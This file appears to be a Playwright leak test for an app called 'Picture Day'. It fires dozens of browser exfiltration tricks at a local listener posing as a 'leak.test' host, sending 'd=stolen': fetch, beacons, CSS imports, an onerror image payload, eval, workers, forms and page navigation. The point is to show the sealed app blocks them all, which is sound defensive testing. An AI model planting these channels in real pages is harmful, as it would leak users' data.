// Tries to get data out of the real app every way we know, while a listener waits to catch anything that arrives.
//   node build.mjs && node test/leak.test.mjs          (needs Playwright with Chromium)
// The same tries run first on an ordinary unprotected page. If the listener didn't catch those, a clean result would mean nothing.
import { createRequire } from 'node:module';
import { createServer } from 'node:http';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
const { chromium } = createRequire(import.meta.url)('playwright');
const root = join(dirname(fileURLToPath(import.meta.url)), '..'), tmp = mkdtempSync(join(tmpdir(), 'pd-leak-'));

// One listener per browser, so the runs can go side by side.
async function listener() {
  const hits = [], c = { hits, sockets: 0 };
  const s = createServer((q, r) => { hits.push((q.headers.host || '').split('.')[0]); r.setHeader('Access-Control-Allow-Origin', '*'); r.setHeader('Content-Type', /script|import/.test(q.url) ? 'text/javascript' : 'text/html'); r.end(''); });
  s.on('connection', () => c.sockets++); s.on('upgrade', (q, k) => { hits.push(q.url.slice(1)); k.destroy(); });
  await new Promise(ok => s.listen(0, '127.0.0.1', ok)); c.port = s.address().port; c.close = () => { s.closeAllConnections(); s.close(); }; return c;
}

// Runs inside the page. Each try goes to its own address so we can tell which one got through.
const pageTries = async port => {
  const u = (t, p = 'x') => `http://${t}.leak.test:${port}/${p}?d=stolen`, el = (t, a) => { const e = document.createElement(t); for (const k in a) e.setAttribute(k, a[k]); document.body.append(e); return e; };
  const T = {
    fetch: () => fetch(u('fetch'), { mode: 'no-cors' }), keepalive: () => fetch(u('keepalive'), { mode: 'no-cors', method: 'POST', body: 'x', keepalive: true }),
    xhr: () => { const x = new XMLHttpRequest(); x.open('GET', u('xhr')); x.send(); }, socket: () => { new WebSocket(`ws://127.0.0.1:${port}/socket`); }, events: () => { new EventSource(u('events')); },
    beacon: () => navigator.sendBeacon(u('beacon'), 'x'), image: () => { new Image().src = u('image'); }, srcset: () => el('img', { srcset: u('srcset') + ' 1x' }),
    cssimage: () => { el('div', {}).style.backgroundImage = `url(${u('cssimage')})`; }, cssimport: () => { el('style', {}).textContent = `@import "${u('cssimport')}";`; }, stylesheet: () => el('link', { rel: 'stylesheet', href: u('stylesheet') }),
    font: () => new FontFace('x', `url(${u('font')})`).load(), script: () => { el('script', {}).src = u('script', 'script'); }, dynimport: () => import(u('dynimport', 'import')),
    frame: () => { el('iframe', {}).src = u('frame'); }, object: () => el('object', { data: u('object') }), embed: () => el('embed', { src: u('embed') }), video: () => { el('video', { preload: 'auto' }).src = u('video'); }, track: () => { const v = el('video', {}); const t = document.createElement('track'); t.default = true; t.src = u('track'); v.append(t); v.textTracks[0].mode = 'showing'; },
    form: () => { const n = el('iframe', { name: 'sink' }); const f = el('form', { action: u('form'), method: 'post', target: 'sink' }); f.submit(); return n; }, svguse: () => { const s = document.createElementNS('http://www.w3.org/2000/svg', 'svg'), i = document.createElementNS('http://www.w3.org/2000/svg', 'image'); i.setAttribute('href', u('svguse')); s.append(i); document.body.append(s); },
    prefetch: () => el('link', { rel: 'prefetch', href: u('prefetch') }), preload: () => el('link', { rel: 'preload', as: 'image', href: u('preload') }), modulepreload: () => el('link', { rel: 'modulepreload', href: u('modulepreload', 'import') }), manifest: () => el('link', { rel: 'manifest', href: u('manifest') }), icon: () => el('link', { rel: 'icon', href: u('icon') }),
    ping: () => { const a = el('a', { href: '#x', ping: u('ping') }); a.click(); }, inlinejs: () => { el('script', {}).textContent = `new Image().src='${u('inlinejs')}'`; }, handler: () => { el('div', {}).innerHTML = `<img src=x: onerror="new Image().src='${u('handler')}'">`; }, evaljs: () => { (0, eval)(`fetch('${u('evaljs')}',{mode:'no-cors'})`); },
    popup: () => { window.open(u('popup')); }, worker: () => { new Worker(URL.createObjectURL(new Blob([`fetch('${u('worker')}',{mode:'no-cors'})`]))); }
  };
  const ran = []; for (const k in T) { ran.push(k); try { Promise.resolve(T[k]()).catch(() => {}); } catch (e) { /* refused */ } await new Promise(r => setTimeout(r, 25)); }
  return ran;
};
const hints = port => { for (const rel of ['preconnect', 'dns-prefetch']) { const l = document.createElement('link'); l.rel = rel; l.href = `http://${rel === 'preconnect' ? 'preconnect' : 'dnsprefetch'}.leak.test:${port}/`; document.head.append(l); } };
const workerTries = async port => {
  const u = t => `http://${t}.leak.test:${port}/x`, out = {};
  const T = { fetch: () => fetch(u('w-fetch')), xhr: () => { const x = new XMLHttpRequest(); x.open('GET', u('w-xhr')); x.send(); }, socket: () => new WebSocket(u('w-socket').replace('http', 'ws')), scripts: () => importScripts(u('w-scripts')), dynimport: () => import(u('w-import')), nested: () => new Worker('data:text/javascript,0'),
    proto: () => Object.getPrototypeOf(Object.getPrototypeOf(self)).fetch.call(self, u('w-proto')), funcs: () => (async () => {}).constructor(`return import('${u('w-func')}')`)(), store: () => indexedDB.open('x'), cache: () => caches.open('x') };
  for (const k in T) { try { await T[k](); out[k] = 'ran'; } catch (e) { out[k] = 'refused'; } }
  return out;
};

async function run(name, url, act) {
  const L = await listener(), file = join(tmp, name + '.json');
  const b = await chromium.launch({ env: Object.fromEntries(Object.entries(process.env).filter(([k]) => !/proxy/i.test(k))), args: ['--host-resolver-rules=MAP *.leak.test 127.0.0.1', `--log-net-log=${file}`, '--net-log-capture-mode=Everything'] });
  const p = await b.newPage(); if (typeof url === 'function') url = url(L.port); await p.goto(url); await p.waitForTimeout(300);
  const extra = await act(p, L.port); await p.waitForTimeout(1500); await b.close(); L.close();
  const looked = [...new Set([...readFileSync(file, 'utf8').matchAll(/([a-z-]+)\.leak\.test/g)].map(m => m[1]))];
  return { got: [...new Set(L.hits)], sockets: L.sockets, looked, ...extra };
}

const plain = createServer((q, r) => { r.setHeader('Content-Type', 'text/html'); r.end('<!DOCTYPE html><body>open page</body>'); }); await new Promise(ok => plain.listen(0, '127.0.0.1', ok));
const app = 'file://' + join(root, 'dist/picture-day.html');
// The reader removes eval from itself, so the test can't reach in from outside. A copy of the app gets the tries planted inside the reader.
const mark = '/* The sealed room.', html = readFileSync(join(root, 'dist/picture-day.html'), 'utf8'); if (html.split(mark).length !== 2) throw new Error('reader not found');
const planted = port => { writeFileSync(join(tmp, 'planted.html'), html.replace(mark, () => `self.addEventListener('message', async () => console.log('READER ' + JSON.stringify(await (${workerTries})(${port}))), { once: true });\n${mark}`)); return 'file://' + join(tmp, 'planted.html'); };

const openPage = () => run('open', `http://127.0.0.1:${plain.address().port}/`, async (p, port) => { const ran = await p.evaluate(pageTries, port); await p.evaluate(hints, port); return { ran }; });
const lockedPage = () => run('locked', planted, async (p, port) => {
  let inWorker = {}; p.on('console', m => { if (m.text().startsWith('READER ')) inWorker = JSON.parse(m.text().slice(7)); });
  const f = p.frames()[1]; await f.click('text=Open the sample yearbook'); await f.waitForSelector('#title');
  const ran = await f.evaluate(pageTries, port); await f.evaluate(hints, port);
  const rtc = await f.evaluate(() => { const has = typeof RTCPeerConnection !== 'undefined'; let viaFrame = false; try { const i = document.createElement('iframe'); document.body.append(i); viaFrame = typeof i.contentWindow.RTCPeerConnection === 'function'; } catch (e) { viaFrame = false; } return { has, viaFrame }; });
  const stored = await f.evaluate(() => { const o = {}; for (const k of ['localStorage', 'sessionStorage', 'indexedDB']) { try { k === 'indexedDB' ? indexedDB.open('x') : window[k].setItem('a', 'b'); o[k] = 'open'; } catch (e) { o[k] = 'refused'; } } try { document.cookie = 'a=b'; o.cookie = document.cookie ? 'open' : 'refused'; } catch (e) { o.cookie = 'refused'; } return o; });
  await p.waitForTimeout(300); return { ran, inWorker, rtc, stored };
});
// Moving the page itself somewhere else, one fresh page per try.
const MOVES = { selfmove: u => { location.href = u; }, topmove: u => { top.location.href = u; }, metarefresh: u => { const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + u; document.head.append(m); }, linkclick: u => { const a = document.createElement('a'); a.href = u; a.target = '_top'; document.body.append(a); a.click(); } };
const moves = () => Promise.all(Object.entries(MOVES).map(async ([n, go]) => [n, await run(n, app, async (p, port) => { await p.frames()[1].evaluate(go, `http://${n}.leak.test:${port}/x?d=stolen`).catch(() => {}); return {}; })]));

const [open, [locked, moved]] = await Promise.all([openPage(), lockedPage().then(async l => [l, await moves()])]);
let bad = 0; const check = (ok, t) => { console.log(ok ? '  ok ' : '  FAIL', t); if (!ok) bad++; };
console.log(`Unprotected page: ${open.got.length} of ${open.ran.length} tries reached the listener. Not caught: ${open.ran.filter(t => !open.got.includes(t)).join(', ') || 'none'}`);
check(open.got.length >= open.ran.length - 3, 'the listener works, so a clean result below means something');
console.log(`Picture Day: ${locked.got.length} of ${locked.ran.length} tries reached the listener`);
check(!locked.got.length && locked.ran.length === open.ran.length, 'nothing arrived ' + locked.got.join(', '));
check(!locked.sockets && !locked.looked.length, 'the browser never opened a connection or looked up an address ' + locked.looked.join(', '));
check(Object.keys(locked.inWorker).length === 10 && Object.values(locked.inWorker).every(v => v === 'refused'), 'all 10 exits from the sealed reader are refused ' + Object.entries(locked.inWorker).filter(x => x[1] !== 'refused').map(x => x[0]));
check(!locked.rtc.has && !locked.rtc.viaFrame, 'peer-to-peer calls are gone');
check(Object.values(locked.stored).every(v => v === 'refused'), 'nothing can be stored in the browser');
if (!open.looked.includes('dnsprefetch')) console.log('  note  this browser ignored address hints (preconnect, dns-prefetch) even on the open page, so this run says nothing about them');
for (const [n, r] of moved) check(!r.got.length && !r.looked.length, `can't walk out by ${n}`);
plain.close(); rmSync(tmp, { recursive: true, force: true });
console.log(bad ? `${bad} FAILED` : 'All clear'); process.exit(bad ? 1 : 0);
